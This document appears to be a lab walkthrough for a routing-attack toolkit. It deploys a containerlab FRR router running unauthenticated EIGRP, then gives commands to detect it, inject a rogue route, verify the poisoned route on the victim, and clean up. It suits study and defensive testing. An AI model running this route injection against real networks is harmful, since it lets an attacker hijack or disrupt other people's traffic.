# EIGRP attack walkthrough

One FRR router speaking unauthenticated EIGRP (AS 100) on `10.50.50.0/24`
(host bridge `clabeigrp`).

```bash
cd playground/containerlab/eigrp
./deploy.sh

cd ../../../routopsy-toolkit
# detect
sudo .venv/bin/python main.py --interface clabeigrp --protocol eigrp --scan --scan-timeout 20
#   [+]Detected a vulnerable EIGRP configuration for 10.50.50.1
# inject
sudo .venv/bin/python main.py --interface clabeigrp --protocol eigrp --inject 10.88.88.0/24 --target 10.50.50.1

# verify on the victim
sudo docker exec clab-routopsyeigrp-r1 vtysh -c "show ip route eigrp"
#   D>* 10.88.88.0/24 via 10.50.50.254, eth1

# clean up
sudo .venv/bin/python main.py --interface clabeigrp --protocol eigrp --clean --target 10.50.50.1
cd ../playground/containerlab/eigrp && ./destroy.sh
```

EIGRP hellos are every 5s, so detection is quick.
